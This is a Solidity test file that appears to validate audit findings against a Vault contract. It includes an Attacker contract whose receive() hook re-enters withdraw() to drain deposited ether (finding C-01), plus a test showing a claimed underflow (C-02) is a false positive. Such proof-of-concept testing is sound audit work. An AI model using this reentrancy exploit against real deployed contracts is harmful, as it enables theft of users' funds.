// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import "../src/Vault.sol";

/// @notice Minimal test harness — no forge-std dependency, so the demo
///         is fully self-contained (no network fetch at build/test time).
interface Vm {
    function deal(address who, uint256 amount) external;
    function prank(address who) external;
}

contract TestBase {
    Vm internal constant vm =
        Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function assertEq(uint256 a, uint256 b, string memory err) internal pure {
        require(a == b, err);
    }
}

/// @notice Reentrancy attacker used by the C-01 proof of concept.
contract Attacker {
    Vault public vault;
    uint256 public reentries;

    constructor(Vault _vault) {
        vault = _vault;
    }

    function attack() external payable {
        vault.deposit{value: 1 ether}();
        vault.withdraw();
    }

    receive() external payable {
        if (address(vault).balance >= 1 ether && reentries < 10) {
            reentries++;
            vault.withdraw();
        }
    }
}

contract VaultTest is TestBase {
    Vault internal vault;
    address internal victim = address(0xCAFE);

    function setUp() public {
        vault = new Vault();
    }

    /// @notice C-01 PoC — reentrancy drains the vault.
    ///         Victim deposits 10 ether; attacker deposits 1 ether then
    ///         re-enters withdraw() and drains all 11 ether.
    ///         EXPECTED: PASSES (vulnerability is real).
    function testReentrancyDrainsVault() public {
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        vault.deposit{value: 10 ether}();

        Attacker attacker = new Attacker(vault);
        vm.deal(address(attacker), 1 ether);
        attacker.attack();

        assertEq(
            address(attacker).balance,
            11 ether,
            "attacker did NOT drain the vault"
        );
    }

    /// @notice C-02 PoC — claimed underflow in withdraw() lets an attacker
    ///         with zero balance drain the vault.
    ///         EXPECTED: FAILS (withdraw() reverts with "nothing to
    ///         withdraw"; Solidity 0.8 checked math + the require() block
    ///         the claimed underflow). A failing PoC means the candidate is
    ///         a false positive and the gate must REJECT it.
    function testUnderflowDrain() public {
        vm.deal(victim, 10 ether);
        vm.prank(victim);
        vault.deposit{value: 10 ether}();

        address attacker = address(0xBEEF);
        vm.prank(attacker);
        vault.withdraw(); // reverts: "nothing to withdraw"
        assertEq(
            attacker.balance,
            10 ether,
            "attacker drained vault via underflow"
        );
    }
}
